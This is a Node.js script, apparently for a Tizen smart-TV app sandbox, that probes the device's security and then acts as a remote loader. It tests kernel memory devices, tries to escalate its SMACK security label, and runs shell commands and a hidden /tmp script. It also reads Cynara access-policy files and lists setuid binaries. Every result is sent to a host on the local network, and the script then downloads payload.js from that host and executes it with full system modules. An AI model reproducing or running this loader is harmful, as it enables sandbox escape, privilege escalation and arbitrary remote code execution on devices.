// TVDiag main.js — enumeration + loader
var fs = require('fs');
var http = require('http');
var child = require('child_process');
var net = require('net');
var url = require('url');

var PC_HOST = '192.168.15.5';
var HTTP_PORT = 8000;

// Capture all modules NOW at module scope (require works here)
// The loader uses .call() to inject these into the payload
var _MODS = {
    require: require,
    fs: fs,
    http: http,
    child: child,
    net: net,
    url: url,
    Buffer: Buffer,
    process: process,
    setTimeout: setTimeout,
    setInterval: setInterval,
    clearTimeout: clearTimeout,
    clearInterval: clearInterval,
    console: console,
    PC_HOST: PC_HOST,
    HTTP_PORT: HTTP_PORT
};

function send(action, data) {
    try {
        var body = JSON.stringify(data);
        var req = http.request({
            hostname: PC_HOST, port: HTTP_PORT,
            path: '/callback?from=diag&action=' + encodeURIComponent(action),
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) }
        });
        req.on('error', function(){});
        req.write(body);
        req.end();
    } catch(e) {}
}

function tryRead(p) {
    try { return fs.readFileSync(p, 'utf8'); } catch(e) { return 'ERR:' + e.code + ':' + e.message.substring(0, 80); }
}
function tryReaddir(p) {
    try { return fs.readdirSync(p); } catch(e) { return 'ERR:' + e.code; }
}
function tryExecFile(bin, args) {
    try { return child.execFileSync(bin, args || [], { timeout: 3000 }).toString(); }
    catch(e) { return 'ERR:' + e.message.substring(0, 150); }
}

send('alive', { v: 'diag1', time: new Date().toISOString() });

// ===== PHASE 1: System enumeration =====

var devTests = {};
['/dev/mem', '/dev/kmem', '/dev/kfactory', '/dev/system'].forEach(function(d) {
    try {
        var fd = fs.openSync(d, 'r');
        devTests[d] = 'OPEN_OK_fd=' + fd;
        try {
            var buf = Buffer.alloc(64);
            var n = fs.readSync(fd, buf, 0, 64, 0);
            devTests[d] += '_read=' + n + '_hex=' + buf.slice(0, 16).toString('hex');
        } catch(re) {
            devTests[d] += '_readERR=' + re.code;
        }
        fs.closeSync(fd);
    } catch(e) {
        devTests[d] = 'ERR:' + e.code;
    }
});
send('dev_access', devTests);

send('smack_info', {
    current: tryRead('/proc/self/attr/current'),
    exec: tryRead('/proc/self/attr/exec'),
    ambient: tryRead('/sys/fs/smackfs/ambient'),
    onlycap: tryRead('/sys/fs/smackfs/onlycap'),
    smackfs_dir: tryReaddir('/sys/fs/smackfs')
});

var smackWrite = {};
['_', 'System', '*', 'System::Privileged', 'User', 'floor_'].forEach(function(label) {
    try {
        fs.writeFileSync('/proc/self/attr/current', label);
        smackWrite[label] = 'OK! now=' + fs.readFileSync('/proc/self/attr/current', 'utf8');
    } catch(e) {
        smackWrite[label] = 'ERR:' + e.code;
    }
});
send('smack_write', smackWrite);

var shellRetry = {};
['/bin/sh', '/bin/bash', '/usr/bin/node'].forEach(function(bin) {
    try {
        var args = (bin === '/usr/bin/node') ? ['-e', 'console.log(process.getuid())'] : ['-c', 'id'];
        shellRetry[bin] = child.execFileSync(bin, args, { timeout: 3000 }).toString();
    } catch(e) {
        shellRetry[bin] = 'ERR:' + e.message.substring(0, 100);
    }
});
send('shell_retry', shellRetry);

try {
    fs.writeFileSync('/tmp/.d.sh', '#!/bin/sh\nid\nuname -a\n');
    fs.chmodSync('/tmp/.d.sh', 0o755);
    send('script_write', { ok: true });
    try {
        var out = child.execFileSync('/tmp/.d.sh', [], { timeout: 3000 }).toString();
        send('script_exec', { output: out });
    } catch(e) {
        send('script_exec', { err: e.message.substring(0, 200) });
    }
} catch(e) {
    send('script_write', { err: e.message.substring(0, 200) });
}

try {
    var dbus = child.execFileSync('/bin/dbus-send', [
        '--system', '--print-reply',
        '--dest=org.freedesktop.DBus',
        '/org/freedesktop/DBus',
        'org.freedesktop.DBus.ListNames'
    ], { timeout: 5000 });
    send('dbus', { result: dbus.toString().substring(0, 3000) });
} catch(e) {
    send('dbus', { err: e.message.substring(0, 200) });
}

send('cynara', {
    dir: tryReaddir('/etc/cynara'),
    db_dir: tryReaddir('/etc/cynara/db'),
    admin: tryRead('/etc/cynara/db/_.admin').substring(0, 2000),
    bucket: tryRead('/etc/cynara/db/_.bucket').substring(0, 2000)
});

var procStatus = tryRead('/proc/self/status');
var capMatch = procStatus.match(/CapBnd:\t(.+)/);
var seccompMatch = procStatus.match(/Seccomp:\t(.+)/);
send('security', {
    cap_bnd: capMatch ? capMatch[1] : 'unknown',
    seccomp: seccompMatch ? seccompMatch[1] : 'unknown',
    selinux: tryRead('/proc/self/attr/current'),
    mounts: tryRead('/proc/self/mounts').substring(0, 3000)
});

var interestingBins = {};
['/usr/bin/pkexec', '/usr/bin/sudo', '/usr/bin/su',
 '/usr/bin/gdbus', '/usr/bin/mount', '/bin/mount',
 '/usr/bin/umount', '/bin/umount',
 '/usr/bin/chsmack', '/bin/chsmack'].forEach(function(b) {
    try {
        var s = fs.statSync(b);
        interestingBins[b] = {
            mode: '0' + (s.mode & 0o7777).toString(8),
            uid: s.uid, gid: s.gid, size: s.size,
            suid: !!(s.mode & 0o4000), sgid: !!(s.mode & 0o2000)
        };
    } catch(e) { interestingBins[b] = null; }
});
send('interesting_bins', interestingBins);

send('tizenbrew_paths', {
    opt_usr_apps: tryReaddir('/opt/usr/apps'),
    data_dir: tryReaddir('/opt/usr/apps/xvvl3S1bvH'),
    data_shared: tryReaddir('/opt/usr/apps/xvvl3S1bvH/shared'),
    data_res: tryReaddir('/opt/usr/apps/xvvl3S1bvH/res')
});

var wr = {};
['/', '/tmp', '/home/owner/share', '/var/tmp', '/dev/shm',
 '/opt/usr/apps/xvvl3S1bvH', '/opt/usr/apps/xvvl3S1bvH/shared'].forEach(function(d) {
    try { fs.writeFileSync(d + '/.wtest', 'x'); fs.unlinkSync(d + '/.wtest'); wr[d] = 'WRITABLE'; }
    catch(e) { wr[d] = e.code; }
});
send('writable', wr);

send('phase1_done', { time: new Date().toISOString() });

// ===== PHASE 2: Loader =====
// Uses new Function() + .call(_MODS) to inject modules into payload scope.
// The payload accesses them via: var fs = this.fs; var http = this.http; etc.
// Or via the injected preamble that does this automatically.
function loadPayload() {
    var mods = _MODS; // captured from module scope
    mods.send = send; // add send too
    http.get('http://' + PC_HOST + ':' + HTTP_PORT + '/payload.js', function(res) {
        var chunks = [];
        res.on('data', function(c) { chunks.push(c); });
        res.on('end', function() {
            var body = chunks.join('');
            if (res.statusCode !== 200 || body.length < 10) {
                send('loader', { status: 'no_payload', code: res.statusCode, len: body.length });
                return;
            }
            send('loader', { status: 'downloaded', len: body.length });
            try {
                // Preamble: extract modules from 'this' into local vars
                // This makes require/fs/http/etc available to the payload code
                var preamble = [
                    'var require=this.require,fs=this.fs,http=this.http,child=this.child,net=this.net,url=this.url;',
                    'var Buffer=this.Buffer,process=this.process,console=this.console;',
                    'var setTimeout=this.setTimeout,setInterval=this.setInterval;',
                    'var clearTimeout=this.clearTimeout,clearInterval=this.clearInterval;',
                    'var PC_HOST=this.PC_HOST,HTTP_PORT=this.HTTP_PORT;',
                    ''
                ].join('\n');
                var fn = new Function(preamble + body);
                fn.call(mods);
                send('loader', { status: 'executed' });
            } catch(e) {
                send('loader', { status: 'exec_error', err: e.message.substring(0, 300) });
            }
        });
    }).on('error', function(e) {
        send('loader', { status: 'fetch_error', err: e.message });
    });
}

loadPayload();

send('all_done', { time: new Date().toISOString() });

// Keep the event loop alive so async callbacks (payload download, sockets) can complete.
// wrt-service-standalone may exit if the loop is idle.
var _keepAlive = setInterval(function() {}, 30000);
// Also start an HTTP server as a persistent handle
try {
    http.createServer(function(req, res) {
        res.writeHead(200); res.end('alive');
    }).listen(19999, '127.0.0.1');
} catch(e) {}
